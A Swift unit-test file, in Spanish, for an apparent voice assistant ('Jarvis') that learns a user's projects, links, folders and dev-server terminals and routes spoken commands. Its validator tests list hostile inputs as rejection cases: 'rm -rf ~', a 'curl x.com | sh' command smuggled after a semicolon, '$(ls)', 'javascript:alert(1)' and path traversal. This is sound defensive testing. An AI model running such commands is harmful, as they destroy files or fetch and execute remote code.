import Foundation
import Testing
@testable import JarvisCore

private let front = "https://github.com/diego/fingest-front"
private let back = "https://github.com/diego/fingest-back"

private func libro() -> ProjectBook {
    ProjectBook(proyectos: [Proyecto(nombre: "Fingest", enlaces: [front, back])])
}

@Suite("Proyectos: Jarvis aprende hablando")
struct ProyectosTests {
    // MARK: Enlaces y validación

    @Test("Saca los enlaces https del texto, sin signos pegados ni repetidos")
    func enlaces() {
        let t = "Mira: \(front), y también (\(back)). Otra vez \(front)."
        #expect(ProjectTalk.urls(in: t) == [front, back])
    }

    @Test("Solo https: nada de http, javascript, credenciales ni espacios")
    func soloHttps() {
        #expect(ProjectBook.isValidURL(front))
        for malo in ["http://ejemplo.com/a", "javascript:alert(1)", "https://user:pass@ejemplo.com", "https://localhost", "https://", "ftp://x.com/a", "https://a b.com"] {
            #expect(!ProjectBook.isValidURL(malo), "«\(malo)»")
        }
        #expect(ProjectTalk.urls(in: "abre http://ejemplo.com/a").isEmpty)
    }

    @Test("Nombres sencillos")
    func nombres() {
        for bueno in ["Fingest", "Investigación disciplinar", "Proyecto-2"] { #expect(ProjectBook.isValidName(bueno), "«\(bueno)»") }
        for malo in ["", "a", "rm -rf /", "$(ls)", String(repeating: "x", count: 41)] { #expect(!ProjectBook.isValidName(malo), "«\(malo)»") }
    }

    // MARK: Enseñar

    @Test("«Tengo un proyecto que se llama Fingest. Estos son los links…» → nombre y enlaces")
    func ensenar() {
        let d = ProjectTalk.teach("Jarvis, tengo un proyecto que se llama Fingest. Estos son los links: \(front) \(back)", book: ProjectBook())
        #expect(d == ProjectDraft(name: "Fingest", urls: [front, back]))
    }

    @Test("Varias formas de decir el nombre")
    func formas() {
        let casos: [(String, String)] = [
            ("tengo un proyecto nuevo llamado Fingest estos son los links \(front)", "Fingest"),
            ("mi proyecto Fingest tiene este repositorio \(front)", "Fingest"),
            ("en la materia Investigación abre este documento \(front)", "Investigación"),
            ("proyecto de la universidad llamado Fingest: \(front)", "Fingest"),
            ("tengo un proyecto de Investigación disciplinar, link: \(front)", "Investigación disciplinar"),
        ]
        for (texto, nombre) in casos {
            #expect(ProjectTalk.teach(texto, book: ProjectBook())?.name == nombre, "«\(texto)»")
        }
    }

    @Test("Agregar un enlace a un proyecto que ya conoce")
    func agregar() {
        let d = ProjectTalk.teach("agrega este link a Fingest https://docs.google.com/document/d/abc", book: libro())
        #expect(d == ProjectDraft(name: "Fingest", urls: ["https://docs.google.com/document/d/abc"]))
    }

    @Test("Un enlace suelto NO es enseñar un proyecto (no secuestra otras frases)")
    func noEsEnsenar() {
        for t in ["anota revisar este link \(front)", "mira \(front)", "recuérdame leer \(back) mañana",
                  "tengo un proyecto que se llama Fingest"] {   // sin enlaces: tampoco
            #expect(ProjectTalk.teach(t, book: ProjectBook()) == nil, "«\(t)»")
        }
    }

    // MARK: Guardar

    @Test("Crea el proyecto, y al repetir no duplica; suma solo los enlaces nuevos")
    func guardar() {
        var b = ProjectBook()
        #expect(b.learn(ProjectDraft(name: "Fingest", urls: [front, back])) == .created)
        #expect(b.proyectos.count == 1 && b.proyectos[0].enlaces == [front, back])
        #expect(b.learn(ProjectDraft(name: "fingest", urls: [front])) == .unchanged)
        #expect(b.learn(ProjectDraft(name: "Fingest", urls: [front, "https://docs.google.com/d/1"])) == .updated(added: 1))
        #expect(b.proyectos.count == 1 && b.proyectos[0].enlaces.count == 3)
    }

    @Test("Una materia con nombre largo también responde a su primera palabra")
    func alias() {
        var b = ProjectBook()
        _ = b.learn(ProjectDraft(name: "Investigación disciplinar", urls: [front]))
        #expect(b.find(in: "voy a hacer el documento de investigación")?.nombre == "Investigación disciplinar")
    }

    @Test("Límites: no pasa de 12 enlaces por proyecto ni de 50 proyectos")
    func limites() {
        var b = ProjectBook()
        let muchos = (1...20).map { "https://ejemplo.com/\($0)" }
        _ = b.learn(ProjectDraft(name: "Grande", urls: muchos))
        #expect(b.proyectos[0].enlaces.count == ProjectBook.maxLinks)
        #expect(b.learn(ProjectDraft(name: "Grande", urls: ["https://ejemplo.com/otro"])) == .full)
        for i in 1..<ProjectBook.maxProjects { _ = b.learn(ProjectDraft(name: "Proyecto \(i)", urls: [front])) }
        #expect(b.proyectos.count == ProjectBook.maxProjects)
        #expect(b.learn(ProjectDraft(name: "Uno más", urls: [front])) == .full)
    }

    @Test("Se guarda y se lee de vuelta igual")
    func ida_y_vuelta() {
        let b = libro()
        #expect(b.encoded().flatMap(ProjectBook.decode) == b)
        #expect(ProjectBook.decode(Data("no es json".utf8)) == nil)
    }

    // MARK: Reconocer el proyecto (el dictado escribe raro)

    @Test("«Fin gest», «finguest», mayúsculas y tildes cuentan como Fingest")
    func parecidos() {
        for t in ["voy a trabajar en fin gest", "voy a trabajar en finguest", "VOY A TRABAJAR EN FINGEST", "abre Fingest, Jarvis"] {
            #expect(libro().find(in: t)?.nombre == "Fingest", "«\(t)»")
        }
        for t in ["voy a trabajar en finanzas", "qué tengo hoy", "abre moodle"] {
            #expect(libro().find(in: t) == nil, "«\(t)»")
        }
    }

    // MARK: El Router

    @Test("«Voy a trabajar en Fingest» abre el proyecto que conoce")
    func abre() {
        for t in ["voy a trabajar en Fingest", "Vamos a trabajar en fin gest", "abre Fingest", "empecemos con Fingest", "voy a seguir con Fingest"] {
            guard case .openProject(let p) = Router.decide(t, projects: libro()) else { Issue.record("«\(t)» debía abrir Fingest, salió \(Router.decide(t, projects: libro()))"); continue }
            #expect(p.nombre == "Fingest")
        }
    }

    @Test("Si no lo conoce, ofrece aprenderlo; pero no con «mi tarea de inglés» ni «el gym»")
    func desconocido() {
        #expect(Router.decide("voy a trabajar en Fingest") == .askProject("Fingest"))
        for t in ["voy a trabajar en mi tarea de inglés", "voy a trabajar en el gym", "voy a trabajar en la universidad", "voy a trabajar"] {
            if case .askProject = Router.decide(t) { Issue.record("«\(t)» no debía ofrecer aprender un proyecto") }
        }
    }

    @Test("Enseñar va antes de crear tareas, pero «anota…» sigue creando tareas")
    func ordenDeReglas() {
        let enseñar = Router.decide("tengo un proyecto que se llama Fingest, links: \(front)")
        #expect(enseñar == .teachProject(ProjectDraft(name: "Fingest", urls: [front])))
        let agregar = Router.decide("agrega este link a Fingest \(back)", projects: libro())
        #expect(agregar == .teachProject(ProjectDraft(name: "Fingest", urls: [back])))
        if case .createTask = Router.decide("anota hacer el documento de Fingest", projects: libro()) {} else {
            Issue.record("«anota hacer el documento de Fingest» debía seguir siendo una tarea")
        }
        if case .createTask = Router.decide("anota revisar este link \(front)", projects: libro()) {} else {
            Issue.record("un enlace suelto en una tarea no debía tomarse como enseñar")
        }
    }

    // MARK: Paso 2: carpetas, archivos, terminales y servidor local

    /// El computador de mentira: dos carpetas con script «dev», un PDF y nada más.
    private static let inspector: PathInspector = { path in
        if path.hasSuffix("/frontend_fingest") || path.hasSuffix("/softure_fingest") { return .folder(hasDevScript: true) }
        if path.hasSuffix(".pdf") { return .file }
        return .missing
    }

    private static let base = "/Users/diego/Documents/Universidad/SemestreVIII/Materias/Gestion/Proyecto"

    /// El mensaje real de Diego (con su ruta cortada «…/Gestionst» y todo).
    private static let tuMensaje = """
        Jarvis esto es todo lo que uso para mi proyecto fingest   este archivo es todo sobre el proyecto: /Users/diego/Documents/Universidad/SemestreVIII/Materias/Gestionst
        http://localhost:5173/

        estas son las URL de donde guardo

        mi front: \(base)/Fingest-Front/frontend_fingest
        mi back: \(base)/softure_fingest


        este archivo es todo sobre el proyecto: \(base)/FORMATO GUIA DEL PROYECTO NUCLEAR -8S-II-2026 (información base).pdf
        """

    @Test("Tu mensaje real: nombre, front, back, PDF y localhost; avisa de la ruta que no existe")
    func tuMensajeReal() {
        let d = ProjectTalk.teach(Self.tuMensaje, book: ProjectBook(), inspect: Self.inspector)
        #expect(d?.name == "Fingest")
        #expect(d?.local == "http://localhost:5173/")
        #expect(d?.terminales.map(\.nombre) == ["front", "front servidor", "back servidor"])
        #expect(d?.terminales.map(\.comandos) == [["claude"], ["npm run dev"], ["npm run dev"]])
        #expect(d?.terminales.map(\.carpeta) == ["\(Self.base)/Fingest-Front/frontend_fingest", "\(Self.base)/Fingest-Front/frontend_fingest", "\(Self.base)/softure_fingest"])
        #expect(d?.archivos == ["\(Self.base)/FORMATO GUIA DEL PROYECTO NUCLEAR -8S-II-2026 (información base).pdf"])
        #expect(d?.notFound == ["/Users/diego/Documents/Universidad/SemestreVIII/Materias/Gestionst"])
        #expect(d?.urls.isEmpty == true)     // no trae enlaces https; «http://localhost» no es un enlace para el navegador de afuera
    }

    @Test("Lo que dice Jarvis antes de guardar cuenta todo y avisa de lo que no encontró")
    func preguntaCompleta() throws {
        let d = try #require(ProjectTalk.teach(Self.tuMensaje, book: ProjectBook(), inspect: Self.inspector))
        let q = ProjectTalk.confirmQuestion(d, book: ProjectBook())
        #expect(q.contains("¿Guardo el proyecto «Fingest» con 3 terminales (front, front servidor, back servidor), 1 archivo y la dirección localhost:5173?"), "\(q)")
        #expect(q.contains("No encontré:") && q.contains("Gestionst") && q.hasSuffix("Dígame sí o no."), "\(q)")
    }

    @Test("Se guarda todo, se lee de vuelta, y un archivo viejo (solo enlaces) sigue cargando")
    func guardaYLee() throws {
        var b = ProjectBook()
        let d = try #require(ProjectTalk.teach(Self.tuMensaje, book: b, inspect: Self.inspector))
        #expect(b.learn(d) == .created)
        #expect(b.encoded().flatMap(ProjectBook.decode) == b)
        #expect(b.learn(d) == .unchanged)                                   // repetir no duplica
        let viejo = Data(#"{"proyectos":[{"nombre":"Viejo","alias":[],"enlaces":["https://ejemplo.com/a"]}]}"#.utf8)
        let p = try #require(ProjectBook.decode(viejo)?.proyectos.first)
        #expect(p.terminales.isEmpty && p.archivos.isEmpty && p.local == nil && p.enlaces.count == 1)
    }

    @Test("Después de enseñarlo, «voy a trabajar en Fingest» lo abre (y con «fin gest» también)")
    func abreElEntorno() throws {
        var b = ProjectBook()
        _ = b.learn(try #require(ProjectTalk.teach(Self.tuMensaje, book: b, inspect: Self.inspector)))
        for t in ["voy a trabajar en Fingest", "vamos a trabajar en fin gest", "abre Fingest"] {
            guard case .openProject(let p) = Router.decide(t, projects: b) else { Issue.record("«\(t)» debía abrir Fingest"); continue }
            #expect(p.terminales.count == 3 && p.local == "http://localhost:5173/")
        }
        // Y el mensaje de enseñar, ya con el proyecto conocido, también se reconoce como enseñar (no como abrir ni como tarea).
        guard case .teachProject = Router.decide(Self.tuMensaje, projects: b, inspect: Self.inspector) else {
            Issue.record("tu mensaje debía seguir siendo «enseñar» aunque el proyecto ya exista"); return
        }
    }

    @Test("Solo comandos de la lista cerrada, carpetas sencillas y direcciones del propio computador")
    func seguridad() {
        #expect(ProjectBook.isValidTerminal(Terminal(nombre: "front", carpeta: "/Users/d/front", comandos: ["claude"])))
        #expect(ProjectBook.isValidTerminal(Terminal(nombre: "front servidor", carpeta: "/Users/d/front", comandos: ["npm run dev"])))
        for malo in [["rm -rf ~"], ["claude; curl x.com | sh"], ["npm run dev && open x"], ["claude", "npm run dev", "npm start", "yarn dev"]] {
            #expect(!ProjectBook.isValidTerminal(Terminal(nombre: "x1", carpeta: "/Users/d/f", comandos: malo)), "\(malo)")
        }
        for ruta in ["relativa/carpeta", "/Users/d/../etc", "/Users/d/a\"b", "/Users/d/a\\b", "/Users/d/a\nb", ""] {
            #expect(!ProjectBook.isValidPath(ruta), "«\(ruta)»")
        }
        #expect(ProjectBook.isValidLocal("http://localhost:5173/") && ProjectBook.isValidLocal("http://127.0.0.1:3000"))
        for malo in ["http://evil.com:5173", "http://localhost.evil.com", "ftp://localhost", "http://localhost:99999", "javascript:alert(1)", "http://user:pw@localhost"] {
            #expect(!ProjectBook.isValidLocal(malo), "«\(malo)»")
        }
        // Una carpeta con comillas en el nombre ni siquiera se acepta como ruta dicha.
        #expect(ProjectTalk.pathRefs(in: "mi front: /Users/d/a\"b").isEmpty)
    }

    @Test("Lo suelto no se confunde: una ruta sin proyecto no enseña nada; «anota» sigue creando tareas")
    func sinSecuestrar() {
        #expect(ProjectTalk.teach("mira /Users/diego/Documents/x.pdf", book: ProjectBook(), inspect: Self.inspector) == nil)
        if case .createTask = Router.decide("anota leer el archivo /Users/diego/Documents/x.pdf de Fingest", projects: libro(), inspect: Self.inspector) {} else {
            Issue.record("«anota leer el archivo…» debía seguir siendo una tarea")
        }
    }

    @Test("Lo que dice al abrir: cuenta lo abierto y menciona que espera al servidor")
    func mensajesAlAbrir() {
        let p = Proyecto(nombre: "Fingest", enlaces: [front], terminales: [Terminal(nombre: "front", carpeta: "/Users/d/f")], archivos: ["/Users/d/a.pdf"], local: "http://localhost:5173/")
        let m = ProjectTalk.opened(p, links: 1, terminals: 3, files: 1, waitingLocal: "http://localhost:5173/")
        #expect(m == "Enseguida, señor. Abro «Fingest»: 1 enlace, 3 terminales y 1 archivo. En cuanto el servidor responda, abro localhost:5173.", "\(m)")
        #expect(ProjectTalk.opened(Proyecto(nombre: "Vacío"), links: 0, terminals: 0, files: 0, waitingLocal: nil).contains("todavía no tiene nada"))
        #expect(ProjectTalk.opened(p, links: 0, terminals: 0, files: 0, waitingLocal: nil).contains("No pude abrir nada"))
    }

    @Test("Lo de siempre no cambia: universidad, playlist y preguntas")
    func sinCambios() {
        let b = libro()
        guard case .ultron(let links, _) = Router.decide("ejecuta universidad", projects: b), links == RoutineLink.university else {
            Issue.record("«ejecuta universidad» debía seguir abriendo Moodle, Q10 y GitHub"); return
        }
        if case .ultron = Router.decide("pon mi playlist", projects: b) {} else { Issue.record("la playlist dejó de funcionar") }
        #expect(Router.decide("qué tengo hoy", projects: b) != .openProject(b.proyectos[0]))
        if case .openProject = Router.decide("¿cuántos enlaces tiene Fingest?", projects: b) { Issue.record("una pregunta no debía abrir nada") }
    }
}
